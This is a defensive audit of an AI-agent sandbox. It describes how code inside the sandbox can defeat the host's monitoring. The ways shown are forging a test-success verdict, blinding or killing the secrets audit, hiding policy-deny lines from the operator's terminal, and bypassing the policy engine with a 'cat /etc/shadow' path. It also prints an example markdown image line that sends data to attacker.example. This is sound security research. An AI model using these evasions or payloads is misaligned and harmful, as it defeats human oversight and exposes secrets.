# Host-consumer audit (BL-05, planned change PC-16)

- **Date:** 2026-12-18
- **Code audited:** branch `research` at `a64200b` (product code identical to `v1.0-baseline`).
- **Status:** exploratory. Nothing here is a confirmatory result, none of it is an `E-nnn` experiment, and no number in
  it may go into the paper without a recorded run in `eval/results/` (rule 2 in `START_HERE.md`).
- **Cites:** only repository files. No external source is cited (none is marked `read` in `RELATED_WORK.md`).
- **Product code changed:** none by the audit itself (D-020). The fixes came afterwards, see section 10. New: `backend/tests/test_host_consumers.py`, the evidence in
  `research/audits/host-consumers-evidence/`, and edits to the research documents.

## 1. Question and scope

D-017 asks for an inventory of every host-side component that reads, parses, executes, uploads or restores data
written by the sandbox. If any exists, a trust-handoff dimension is added; if none, the threat model says so. This audit
reads every row of `CODEMAP.md` section 4 and everything else that handles sandbox-written data (the table has been
extended, see section 6), and tests what could be tested.

A **host consumer** here is any code outside the sandbox container that acts on bytes, names or numbers that a process
inside it produced: the control plane, the egress proxy container, the operator's browser and terminal, and the scenario
runner.

## 2. How each statement was established

Every finding carries one of these tags. A statement without a tag has only been read.

| Tag | Meaning |
| --- | --- |
| `run` | Executed against a real Docker container with the product's own classes (`Sandbox`, `measure.audit`, `run_task`). |
| `run-local` | Executed without a container: the same scripts or functions run on a local directory or with a fake sandbox. |
| `run-js` | Executed with the exact JavaScript library versions in `frontend/package-lock.json`, outside a browser. |
| `read` | Established by reading the code only. Not exercised. |

### Environment (record per D-015; exploratory)

| Item | Value |
| --- | --- |
| Docker engine / API | 29.1.3 / 1.52, runc 1.3.4, cgroup v1, `cgroupfs`, overlayfs |
| Host kernel | 6.18.44 (Ubuntu 24.04 userland) |
| Python / packages | 3.12.3, docker-py 7.2.0, fastapi 0.168.2, starlette 1.10.0, pytest 9.2.0 |
| Node / UI libraries | v22.23.5, `react-markdown` 10.1.0, `@xterm/headless` 6.0.0 (same version as `@xterm/xterm` in the lockfile) |
| **Sandbox image** | **A stand-in, not the official `python:3.12-slim`.** The official image could not be pulled on this host, so a local image of the same tag was built from this machine's userland (`build_standin_image.sh`). Its `tar`, `stat`, coreutils and Python build differ from Debian's. |

Consequence: every `run` result shows that the mechanism exists in the product's code and in a real container. Whether
the exact numbers (sizes, timings, throughput) carry over to the official image is **not established** (BL-27).

### Product tests as a baseline (this environment)

Run file by file, on an untouched copy, before any change (44 test files; the saved log is not part of this change).

- **Passed:** 36 files, including `test_docs.py`, `test_report_measured.py`, `test_artifacts.py` and `test_scenarios_repo.py`.
- **Not run:** `test_attacks.py` (all 17 tests carry the `attacks` marker, which this run excluded; CI runs them separately).
- **Failed for environmental reasons:** `test_egress.py` (3 tests; the two PyPI tests need internet, the third was not
  investigated) and `test_scenarios_repo_v2.py` (3 real-hook tests; the hostile dependency never fired in the stand-in
  image, cause not investigated).
- **Failed first, passed after cleanup:** `test_api_docker.py` (1) and `test_sandbox_basic.py` (2) failed because of
  containers left by earlier interrupted runs and because the first stand-in image lacked `wc` and had a 0755 `/tmp`.
  Both files then passed together (10 tests) on a clean daemon.
- **Not finished within the time limit:** `test_agent_loop.py`, `test_policy_loop.py` and `test_watch_loop.py` (slow
  Docker tests). Of `test_watch_loop.py` only the first two tests were seen to pass; the rest did not complete.

This is not a substitute for E-000 (BL-08).

## 3. Summary of findings

"Wrong result" means the reach profile or a success verdict is wrong without any sign of it. "Operator misled" means a
person supervising the run sees something false. "Host resource" means the control plane spends memory, disk or time that
no report dimension counts.

| ID | Finding | Where | What goes wrong | Established | Test |
| --- | --- | --- | --- | --- | --- |
| HC-01 | The report drops `scan_truncated` | `ledger/report.py` `_secrets` | Wrong result: a scan cut short by the 3 MB cap is reported as measured and clean | `run` | `test_hc01_*` |
| HC-02 | The 256 KB per-file cap is silent | `sandbox/measure.py` `_BLOB` | Wrong result: a secret past 256 KB in a file is missed and nothing says so | `run`, `run-local` | `test_hc02_*` |
| HC-03 | File content containing the section separator hides what follows | `sandbox/measure.py` `_BLOB`, `_sections` | Wrong result: a secret or a copied decoy is missed | `run`, `run-local` | `test_hc03_*` (2) |
| HC-04 | Content at decoy paths is never scanned | `sandbox/measure.py` `_BLOB` | Wrong result: a real secret written over a decoy path is missed | `run`, `run-local` | `test_hc04_*` |
| HC-05 | One file name that is not valid UTF-8 aborts the whole scan | `sandbox/measure.py` `_BLOB` | Scan not done (reported as `incomplete: ['scan']`) | `run`, `run-local` | `test_hc05_*` |
| HC-06 | The same kind of name makes `GET /api/tasks/{id}/report` fail | `api/app.py`, `ledger/report.py` | Host: HTTP 500 for the JSON report that the UI's Report view uses | `run` | `test_hc06_*` |
| HC-07 | `Sandbox.exec` keeps all output in memory | `sandbox/docker_provider.py` | Host resource | `run` | `test_hc07_*` |
| HC-08 | One ledger event per skipped file, without limit | `artifacts/export.py` | Host resource, ledger growth | `run` | `test_hc08_*` |
| HC-09 | The scenario success verdict can be forged by the code under test | `scenarios/repo_fix_v2.py` (and the same pattern in `repo_fix.py`) | Wrong result: a broken library passes | `run` | `test_hc09_*` |
| HC-10 | The terminal view obeys C1 control characters | `frontend/src/Terminal.tsx` | Operator misled | `run-js`, `run` (ledger part) | `test_hc10_*` (source text) |
| HC-11 | Markdown images in model output load from any host | `frontend/src/Md.tsx` | Outbound request from the operator's browser; blocked by the deployed CSP | `run-js`, `read` (CSP) | `test_hc11_*` (source text), CSP guard |
| HC-12 | Deeply nested JSON raises `RecursionError`, which is not caught | `sandbox/browser.py`, `sandbox/measure.py` | Task or audit crashes | `run-local` | `test_hc12_*` (2) |
| HC-13 | A leftover process in the container can kill the in-sandbox audit | `sandbox/measure.py` (design) | Audit `incomplete` in all 6 runs (scan missed in 5), not forged | `run` | none (needs a container) |
| OB-1 | `write_file` / `read_file` paths are quoted into `sh -c` and bypass the policy engine | `agent/loop.py` | Out of scope for this audit; recorded | `run` | none |

Counts: 13 findings plus 1 observation. 14 new tests are strict `xfail`; 9 are controls that pass (23 tests in all).

## 4. Findings

Each finding says what was observed, how to see it again, and what it means for the study. Fix directions are
suggestions only. Nothing was fixed (D-020: each fix is a planned change with a number, tests first, default behaviour
unchanged where possible).

### HC-01 The report drops `scan_truncated` (`run`)

`measure.audit` records `secrets.scan_truncated` when the 3 MB total cap is reached. `report.py: _secrets` does not copy
it. With 14 files of 250 KB sorted before the file that holds a real secret, the audit says `scan_truncated = True`
and the report says `status: measured`, `scanned_inside: True`, `real_secrets_in_sandbox: False`,
`incomplete: []`, with no `scan_truncated` field (`results/exp2_report_and_api.txt`, case D).

The frontend does not compensate: `Report.tsx` does not refer to `scanned_inside` or `incomplete`, and its headline text
"no real secret in the sandbox" and the green "measured" chip depend only on `real_secrets_in_sandbox` and `status`
(`read`; the UI was not rendered).

Meaning: a false negative on the secrets dimension that an agent can cause with ordinary file writes. It is a concrete
instance of H2. Direction: carry the flag into the report and list the scan as incomplete when it is set.

### HC-02 The per-file cap is silent (`run`, `run-local`)

`_BLOB` reads at most 256 KB of each file (`PER`). Only the 3 MB total sets `trunc`. A secret after 300 KB of padding in
one file is not found and `scan_truncated` is `False` (`results/exp1_secret_scan.txt`, case B). The docstring of
`measure.py` says the scan reports when it hits a cap. The 8 KB read of each process environment has the same shape
(`read`, not tested).

### HC-03 Content containing the separator hides what follows (`run`, `run-local`)

Sections of the scan output are separated by `\0@@<label>\0`. File content is written raw. A file whose content is
`\0@@` followed directly by a secret yields a "section" whose label is the secret and whose data is empty: the secret is
not found (case A). With `\0@@x\0` in front of a copied decoy, the section gets the label `x`, not `file:...`, and
decoy matching only looks at `file:` labels, so the copy is not reported (case A3). Process environments are
NUL-separated, so an environment entry whose name starts with `@@` may have the same effect (`read`, not tested).

This is not the encoded-secret limitation already listed in `SECURITY.md`: the secret is in the clear. Direction:
length-prefix the sections instead of scanning for a separator.

### HC-04 Decoy paths are never scanned (`run`, `run-local`)

`_BLOB` skips every path in the decoy set. A real secret written over `/tmp/.env` is not found (case E). The canary
state records that the decoy was modified, but the report has no dimension for modified decoys (`read`).

### HC-05 One non-UTF-8 file name aborts the scan (`run`, `run-local`)

`emit("file:" + p, data)` calls `label.encode()` outside the `try`. A name that is not valid UTF-8 (for example
`touch "/tmp/$(printf '\377')"`) raises `UnicodeEncodeError`, the script exits non-zero and the audit records
`incomplete: ['scan']` and `scanned_inside: False` (case C). The report shows this honestly in its data (`incomplete:
['scan']`). The headline text in `Report.tsx` still depends only on `real_secrets_in_sandbox` (see HC-01).

### HC-06 The JSON report endpoint fails for such names (`run`)

When the name is in `/workspace`, the manifest lists it as `'/workspace/\udcff'`. The ledger and its verification cope
(canonical JSON is ASCII-escaped, and `GET /api/ledger/verify/{id}` returned 200), and so do the SSE stream, the HTML
report and the artifact list. The JSON report does not: FastAPI renders it as UTF-8 and a lone surrogate raises, which
the server turns into **HTTP 500** (case F). The UI's Report view calls this endpoint (`api.ts: getReport`).

### HC-07 `Sandbox.exec` keeps all output in memory (`run`)

`exec_capped` has a cap and its docstring says why; `exec` has none, and it carries the agent's own commands. In a
real container (`results/exp3_exec_output_memory.txt`): a command printing 50 MB was kept in full, 20.1 s, control-plane
peak memory 29 MB to 125 MB (about 2.5 times the output). A 200 MB command hit the 60 s deadline and the peak was
358 MB. Two runs of the script gave 17.9 s and 20.1 s for the first case and 365 MB and 358 MB for the second. In practice the deadline and the stream throughput bound it (about 2.5 MB/s here, unverified on other hosts),
so this is a resource exposure, not unbounded growth. No report dimension counts it: the compute dimension reads the
container's cgroup, not the control plane.

The test only checks the length of the returned string. A fix that truncates after reading would pass it without
saving memory; the real fix streams, as `exec_capped` does.

### HC-08 One ledger event per skipped file (`run`)

An agent that creates 30,000 empty files makes the honest exporter emit 29,940 `artifact.skipped` ledger events
(`results/exp4_export_and_json.txt`, 0.6 s). A forged export stream fits 1,326,315 skip records under the 25 MB output cap;
parsing took 6.9 s (`run-local`). Events are small, but each is hashed into the chain and written to disk, and the API
and the report read them back.

### HC-09 The scenario success verdict can be forged (`run`, `run-local`)

`repo_fix_v2` runs the visible and hidden tests in one Python process that imports the agent's library, and the host
takes the last line starting with `@@CHECK@@`. A library that registers an `atexit` handler printing such a line after the
runner has finished controls the verdict. In a real container a library left broken (3/8 visible, 5/16 hidden tests
passing, `passed=False`) became `passed=True`, 8/8 and 16/16, with all three bugs listed as fixed
(`results/exp5_scenario_verdict.txt`). The same pattern is in `repo_fix.py` (`read`).

Why it matters: success rate and the facts the check reports (for example `hook_escaped`) feed RQ1 and RQ3. For an
agent that behaves honestly the effect is zero; for a hijacked agent, which is the case the study is about, success is
over-counted and a containment fact can be hidden. A nonce in the verdict line does not help (the code under test shares
the process and can read it). The verdict has to be produced where the code under test cannot influence it, for example
by running the tests in a fresh container from files the host hashes. This is a design question for PC-5.

### HC-10 The terminal view obeys C1 controls (`run-js`, `run`)

`Terminal.tsx: clean` removes `\x00-\x08\x0b-\x1f\x7f`. It does not remove U+0080 to U+009F. xterm.js executes them: with
`@xterm/headless` 6.0.0, `\u009b2J\u009bH` in a tool result cleared the screen and erased an earlier real
`[policy:deny]` line, while the ESC form of the same sequence was stripped as intended
(`results/term_c1.txt`). The byte survives the whole path: a command printing it produced a stored `tool.result`
containing U+009B, escaped as `\u009b` on disk (`results/exp6b_c1_bytes_in_ledger.txt`, `run`). The tool name in
`tool.call` events is also not passed through `clean` (`read`).

Meaning: the operator can be shown a terminal that hides or fakes policy decisions. Direction: strip C1 as well.

### HC-11 Markdown images load from any host (`run-js`)

`Md.tsx` renders model output with `react-markdown` 10.1.0 and no `img` override. Raw HTML is escaped and a
`javascript:` link is emptied (as its comment says), but `![x](https://attacker.example/c.png?d=...)` becomes an `<img>`
(and a preload link), so the operator's browser makes a request chosen by the model's text (`results/md_image.txt`).
That would bypass the sandbox's egress allowlist. The deployed `Caddyfile` sets `img-src 'self' blob: data:`
(`connect-src 'self'`), which blocks it (`read`; not tested against a running proxy). The Vite dev server sets no CSP
(`read`), so in development the request goes out. A passing test now guards the CSP line.

### HC-12 Nested JSON raises `RecursionError` (`run-local`)

`BrowserSandbox.call` and `measure.run_manifest` catch `ValueError` around `json.loads`. Input such as 100,000 `[` raises
`RecursionError`, which is not a `ValueError`. The artifact export header is safe up to depth 4,000 (its header cap is
4,096 bytes; `run-local`). Reachability: the browser reply only from a compromised browser container; the manifest only if a
process in the container could replace the audit script's output (HC-13 shows such a process can kill that script, not that
it can replace its output). Whether the exception ends a task cleanly was not run
end to end (`read`: it is not caught inside `do_browse`).

### HC-13 A leftover process can kill the in-sandbox audit (`run`)

Processes the agent leaves running share the container's user. A background Python loop that polls `/proc` every 20 ms
and kills any `python3 -I` process interfered with the audit in all six runs, but not identically
(`results/exp6c_leftover_process.txt`). In five runs both the scan and the manifest were killed: the audit reported
`incomplete: ['scan', 'manifest']`, `scanned_inside: False`, and a real secret that was present was not found. In one run
only the manifest was killed and the secret was found. The outcome is a race between the killer's polling and the
short-lived audit scripts, so it is probabilistic, and six runs say nothing about the rate under other conditions.

It was not possible to forge a clean result this way (a killed script exits non-zero, which the host treats as
incomplete), so the effect is a partial or complete denial of measurement, and the report says so in its data. The
report's `status` string still reads `measured`.

Correction recorded: a first attempt gave a negative result because the stand-in image had no `setsid`, so the loop never
started. The corrected experiment is the one saved. This supports the plan for an observer outside the container (PC-3).

### OB-1 Observation outside the audit's scope: `write_file` paths reach a shell unevaluated (`run`)

`write_file` and `read_file` build a shell command from the path, and the path may contain `'`. The strict policy
evaluates `run_shell` only. `cat /etc/shadow > s1` was blocked (approval required); the same command inside a
`write_file` path ran and created `s2` (`results/exp6a_write_file_policy.txt`). The command runs inside the sandbox, so it
is a policy-engine bypass, not a handoff. It supports H1a (the policy engine is not the boundary). No test was added: it
has no planned-change number.

## 5. Consumers reviewed with no finding, and suspicions not exercised

Read and judged sound, not exercised unless stated:

- `artifacts/serve.py`: the content type never comes from the sandbox; `nosniff`, a restrictive CSP and attachment
  disposition are set. `artifacts/store.py` and `index.py`: names are validated; `clean_name` removes leading dots and
  separators. (`valid_name` uses `$`, which also matches before a trailing newline; unreachable because `clean_name`
  runs first. Hardening only.)
- `sandbox/snapshot.py`: the archive is created and extracted inside containers and is never extracted on the host.
  A hostile archive on restore was not exercised.
- `ledger/chain.py`: ASCII-escaped canonical JSON, so a lone surrogate does not break the chain (verify returned 200).
- SSE framing in `api/tasks.py`: one JSON line per event.
- `ledger/report.py: render_html`: every interpolated field goes through `html.escape` (`read`; the existing tests cover
  it; not fuzzed here).

Suspected, not exercised (candidates for a follow-up, none is a finding):

- S-1 `egress/manager.py`: host names from the proxy log (up to 64 KiB per request line) go into ledger events and the
  report without a length cap, and the manager re-reads the log on every poll.
- S-2 `scenarios/runner.py` writes the agent's saved files under `runs/` on the host, with names that cannot start with
  a dot. `backend/pytest.ini` sets `testpaths = tests` and `norecursedirs = runs`, so `pytest` run in `backend/` does not
  collect them. Running `pytest` from the repository root has no such setting; not exercised.
- S-3 `scenarios/runner.py` prints raw reason text (which can include sandbox output) to the operator's terminal.
- S-4 Downloaded artifacts keep the agent-chosen file name and extension.
- S-5 `policy/injection.py` runs regular expressions over page text on the host. Input is clipped to about 36,000
  characters by the browser worker; run time on adversarial input was not measured.
- S-6 Attack Lab verdicts in `attacks/catalog.py` parse sandbox output (scripted attacker; fine for development, but
  they are not independent evidence in an experiment).

## 6. Answer to D-017

Host-side consumers of sandbox-written data exist, and several of them act on it in ways the current report does not
describe: the audit scan and report builder (HC-01 to HC-06, HC-13), the control plane's buffers and ledger (HC-07,
HC-08), the scenario success check (HC-09), and the operator's terminal and browser (HC-10, HC-11). Under D-017's own
rule a trust-handoff dimension is therefore added to the study. Recorded as D-022 (proposed until both authors confirm).
The form of the dimension is not decided here: it may be a report field, a group of attacks, or both (BL-13, BL-15).

`CODEMAP.md` section 4 was extended with the consumers found while reading (docker provider `exec`, egress manager and
proxy, scenario checks and runner, CLI) and with a result column.

## 7. What this means for the plan

- **Measurement validity (RQ2, H2).** HC-01 to HC-05 and HC-13 are false negatives or missing coverage in the secrets
  and filesystem dimensions that were found by reading, before any ground-truth test exists. BL-15 should start from them:
  each is a ready-made case for "what the audit can and cannot see".
- **Held-out set (rule 4).** The inputs in this audit are now known. They are development material; held-out attacks for
  the handoff group (BL-13) must be written separately and not tuned against.
- **Scenario checks (PC-5).** HC-09 means a success check that runs in the agent's process cannot be used for hijacked
  agents. Decide the check's form before pre-registering any scenario experiment.
- **Fixes.** Each fix is its own planned change. When it lands, its `xfail` marker is removed in the same commit (strict
  mode fails the test run otherwise). Under a plausible one-line fix, 13 of the 14 `xfail` tests passed in a throwaway
  copy of the repository (HC-01 to HC-08, HC-10 to HC-12); HC-09 needs a redesign. The throwaway copy is not part of this
  change.

## 8. Limits of this audit

- The sandbox image was a stand-in (section 2). Re-run on the official image (BL-27).
- One kernel, one Docker version, cgroup v1 only.
- Front-end behaviour was tested with the libraries' own parsers, not in a browser.
- The proxy container, the browser worker and the deploy scripts were read, not run.
- Not everything in `eval/` or the deploy scripts was read for host consumers; the harness has no product dependency
  (D-020).

## 9. Reproduction

Everything is in `research/audits/host-consumers-evidence/` (`README.md` there). The tests need no Docker:
`cd backend && python -m pytest -q tests/test_host_consumers.py`.

## 10. Resolution (2026-12-19, BL-26, D-024)

The sections above describe the code as it was audited and are left as written. Afterwards each finding was either fixed
under its own planned change or recorded as a limitation. The `xfail` tests listed here now pass, without their marker.

| Finding | Decision | Change | What changed |
| --- | --- | --- | --- |
| HC-01 | fixed | PC-18 | report carries `scan_truncated` and `scan_complete`; the view says the scan was incomplete |
| HC-02 | fixed | PC-19 | a file longer than the per-file cap, or cut by the total cap, sets `scan_truncated` |
| HC-03 | fixed | PC-20 | scan output is framed by length; unreadable output is `scan:unreadable_output` |
| HC-04 | fixed | PC-21 | decoy paths are searched, under their own label |
| HC-05 | fixed | PC-22 | labels are encoded with `surrogateescape` |
| HC-06 | fixed | PC-23 | strings in the report are backslash-escaped where they cannot be encoded |
| HC-07 | fixed | PC-24 | `Sandbox.exec` streams and caps at 4,000,000 bytes (`ExecResult.truncated`) |
| HC-08 | fixed | PC-25 | first 50 skipped files by name, one summary event with the count |
| HC-09 | redesigned | PC-26, D-023 | verdict decided on the host from raw answers; expected values stay on the host |
| HC-10 | fixed | PC-27 | C1 controls are stripped in the terminal view |
| HC-11 | fixed | PC-28 | an image in model markdown is shown as its alt text |
| HC-12 | fixed | PC-29 | `RecursionError` is handled with `ValueError` |
| HC-13 | limitation | none | a process the agent leaves running can kill the in-sandbox scan, which is then reported as `incomplete`; fixing it needs an observer outside the container (PC-3) and a container to test it honestly |
| OB-1 | limitation | none | file tools pass their path to a shell command; this is evidence for H1a and is kept as a measured property |

How the fixes were checked, and what that does not show:

- Every fix is tested without Docker, with the same stand-ins as the audit. The suite without Docker went from 815 passed and
  14 `xfail` to 914 passed with no `xfail`, and the same 27 tests as before fail or error, all because there is no Docker daemon.
- Not run against a real container: the in-sandbox scan (PC-19 to PC-22) ran on a local directory; `Sandbox.exec` (PC-24) ran
  against a fake of the streaming calls, and the real path is the one `exec_capped` already uses; the scenario checks (PC-26)
  ran through a local stand-in for the sandbox. BL-27 and BL-08 re-run them on a real one.
- HC-07's memory bound is measured on the fake (peak allocation while 100 MB is printed), not on the control plane under load.
- The telemetry hook's facts in `fix_repo_v2` are still read from a file the agent can change, and are labelled so in the
  report (`hook_source`). They never decide a pass.
- Two behaviours changed on purpose and are listed in D-023 and D-024: a scenario result must be exactly a `Decimal`, and
  `Sandbox.exec` no longer returns more than 4,000,000 bytes of output.
